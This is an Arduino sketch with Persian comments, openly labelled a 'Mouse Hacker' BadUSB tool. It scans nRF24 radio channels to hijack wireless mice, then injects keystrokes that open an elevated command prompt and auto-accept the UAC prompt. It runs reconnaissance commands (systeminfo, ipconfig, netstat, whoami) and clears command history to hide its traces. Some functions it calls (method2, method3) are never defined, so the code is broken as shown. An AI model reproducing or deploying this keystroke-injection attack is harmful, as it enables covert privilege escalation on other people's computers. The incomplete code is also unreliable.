/*
Advanced Mouse Impersonator with BadUSB capabilities
اتصال خودکار + اجرای پayload + پاکسازی ردپا
*/

#include <Keyboard.h>
#include <Mouse.h>
#include "RF24.h"

RF24 radio(7, 8); // CE, CSN

// Payloads مختلف
const char* payloads[] = {
  // Payload 1: تایپ متن ساده
  "Hello from your mouse! 😈\n",
  
  // Payload 2: باز کردن CMD و اجرای دستور
  "[Windows PowerShell]\n"
  "Start-Process powershell -Verb runAs\n"
  "sleep 2\n"
  "echo 'System compromised'\n",
  
  // Payload 3: جمع‌آوری اطلاعات سیستم
  "systeminfo\n"
  "ipconfig /all\n"
  "netstat -an\n"
  "whoami\n",
  
  // Payload 4: ایجاد فایل و اجرا
  "echo Hacked > C:\\Windows\\Temp\\hack.txt\n"
  "notepad C:\\Windows\\Temp\\hack.txt\n"
};

class AdvancedMouseHacker {
private:
  bool isConnected = false;
  unsigned long lastPacket = 0;
  
public:
  void begin() {
    Serial.println("🔓 Advanced Mouse Hacker v2.0");
    Serial.println("==============================");
    
    // جستجوی خودکار ماوس
    autoDiscover();
  }
  
  void autoDiscover() {
    Serial.println("🎯 Auto-discovery mode...");
    
    // الگوریتم کشف هوشمند
    for (int attempt = 0; attempt < 3 && !isConnected; attempt++) {
      Serial.print("Attempt ");
      Serial.println(attempt + 1);
      
      if (quickScan()) {
        isConnected = true;
        Serial.println("✅ Successfully hijacked mouse!");
        startInjection();
      }
    }
    
    if (!isConnected) {
      Serial.println("⚠️ Using virtual mouse mode");
      useVirtualMouse();
    }
  }
  
  bool quickScan() {
    // اسکن سریع کانال‌های پرکاربرد
    int commonChannels[] = {2, 10, 20, 30, 40, 50, 60, 70, 80, 90, 100};
    
    for (int ch : commonChannels) {
      radio.setChannel(ch);
      radio.startListening();
      
      if (detectTraffic(ch)) {
        return establishConnection(ch);
      }
    }
    
    return false;
  }
  
  bool detectTraffic(int channel) {
    // تشخیص ترافیک در کانال
    unsigned long start = millis();
    int packetCount = 0;
    
    while (millis() - start < 50) {
      if (radio.available()) {
        packetCount++;
      }
    }
    
    return (packetCount > 3);
  }
  
  bool establishConnection(int channel) {
    Serial.print("Establishing connection on channel ");
    Serial.println(channel);
    
    // روش‌های مختلف اتصال
    return (method1(channel) || method2(channel) || method3(channel));
  }
  
  bool method1(int channel) {
    // روش ۱: ارسال بسته‌های جعلی
    radio.stopListening();
    radio.setChannel(channel);
    
    // ارسال بسته‌های handshake جعلی
    for (int i = 0; i < 10; i++) {
      byte fakePacket[] = {0x00, 0x00, 0x00, 0x00};
      radio.write(&fakePacket, sizeof(fakePacket));
      delay(10);
    }
    
    return true;
  }
  
  void startInjection() {
    Serial.println("\n💉 Starting injection sequence...");
    
    // تأخیر برای اطمینان از اتصال
    delay(2000);
    
    // اجرای مرحله‌ای payloadها
    executeStagedPayload();
  }
  
  void executeStagedPayload() {
    // مرحله ۱: غیرفعال کردن دفاع‌ها (اختیاری)
    // disableDefenses();
    
    // مرحله ۲: باز کردن ترمینال
    openTerminal();
    delay(1000);
    
    // مرحله ۳: تایپ متن
    typeText(payloads[0]);
    delay(500);
    
    // مرحله ۴: اجرای دستورات
    executeCommands();
    
    // مرحله ۵: پاکسازی
    cleanup();
  }
  
  void openTerminal() {
    Serial.println("Opening terminal...");
    
    // Win + R
    Keyboard.press(KEY_LEFT_GUI);
    Keyboard.press('r');
    delay(100);
    Keyboard.releaseAll();
    delay(500);
    
    // CMD با Administrator
    Keyboard.print("powershell Start-Process cmd -Verb runAs");
    delay(100);
    Keyboard.press(KEY_RETURN);
    delay(100);
    Keyboard.release(KEY_RETURN);
    
    delay(2000); // صبر برای UAC
    
    // اگر UAC ظاهر شد، تأیید کنید
    Keyboard.press(KEY_LEFT_ARROW);
    delay(100);
    Keyboard.release(KEY_LEFT_ARROW);
    delay(100);
    Keyboard.press(KEY_RETURN);
    delay(100);
    Keyboard.release(KEY_RETURN);
    
    delay(2000); // صبر برای باز شدن CMD
  }
  
  void typeText(const char* text) {
    Serial.print("Typing: ");
    Serial.println(text);
    
    for (int i = 0; text[i] != '\0'; i++) {
      char c = text[i];
      
      if (c == '\n') {
        Keyboard.press(KEY_RETURN);
        delay(50);
        Keyboard.releaseAll();
      } else if (c == '[') {
        Keyboard.press(KEY_LEFT_ALT);
        Keyboard.press(KEY_F1);
        delay(100);
        Keyboard.releaseAll();
      } else {
        Keyboard.press(c);
        delay(20);
        Keyboard.release(c);
        delay(20);
      }
    }
  }
  
  void executeCommands() {
    Serial.println("Executing commands...");
    
    // لیست دستورات
    const char* commands[] = {
      "echo [*] Mouse Hijack Successful",
      "echo [*] Time: %time%",
      "echo [*] Date: %date%",
      "echo [*] User: %username%",
      "echo [*] Running from: %cd%",
      "timeout /t 3",
      "exit"
    };
    
    for (const char* cmd : commands) {
      Keyboard.print(cmd);
      Keyboard.press(KEY_RETURN);
      delay(100);
      Keyboard.release(KEY_RETURN);
      delay(500);
    }
  }
  
  void cleanup() {
    Serial.println("Cleaning up...");
    
    // بستن پنجره‌ها
    Keyboard.press(KEY_LEFT_ALT);
    Keyboard.press(KEY_F4);
    delay(100);
    Keyboard.releaseAll();
    
    // پاکسازی command history
    Keyboard.print("doskey /reinstall");
    Keyboard.press(KEY_RETURN);
    delay(100);
    Keyboard.release(KEY_RETURN);
    
    Serial.println("✅ Cleanup completed");
  }
  
  void useVirtualMouse() {
    Serial.println("Using virtual HID mouse...");
    
    // حرکت ماوس مجازی
    for (int i = 0; i < 5; i++) {
      Mouse.move(10, 0, 0);
      delay(100);
      Mouse.move(-10, 0, 0);
      delay(100);
    }
    
    // کلیک راست برای منوی context
    Mouse.click(MOUSE_RIGHT);
    delay(500);
    
    // بازگشت به حالت عادی
    Keyboard.press(KEY_ESC);
    delay(100);
    Keyboard.release(KEY_ESC);
  }
};

AdvancedMouseHacker hacker;

void setup() {
  Serial.begin(115200);
  delay(1000);
  
  Keyboard.begin();
  Mouse.begin();
  
  if (!radio.begin()) {
    Serial.println("nRF24 failed, using virtual mode only");
  }
  
  hacker.begin();
}

void loop() {
  // نگه‌داری اتصال
  static unsigned long lastKeepAlive = 0;
  
  if (millis() - lastKeepAlive > 5000) {
    // ارسال keep-alive packet
    sendKeepAlive();
    lastKeepAlive = millis();
  }
}

void sendKeepAlive() {
  byte keepAlive[] = {0xFF, 0x00, 0x00, 0x00};
  radio.write(&keepAlive, sizeof(keepAlive));
}